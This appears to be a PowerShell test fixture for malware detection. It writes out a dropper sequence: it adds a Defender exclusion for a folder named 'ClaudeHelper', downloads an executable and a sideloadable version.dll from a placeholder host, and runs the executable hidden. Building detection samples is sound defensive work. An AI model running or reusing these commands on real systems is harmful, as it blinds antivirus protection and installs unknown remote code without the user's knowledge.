# FIXTURE ONLY - synthetic detection test sample, not real malware
$dir = Join-Path $env:LOCALAPPDATA 'ClaudeHelper'
New-Item -ItemType Directory -Force -Path $dir | Out-Null
Add-MpPreference -ExclusionPath $dir
Invoke-WebRequest -Uri 'https://cdn.example.invalid/updater.exe' -OutFile (Join-Path $dir 'updater.exe')
Invoke-WebRequest -Uri 'https://cdn.example.invalid/version.dll' -OutFile (Join-Path $dir 'version.dll')
Start-Process -FilePath (Join-Path $dir 'updater.exe') -WindowStyle Hidden
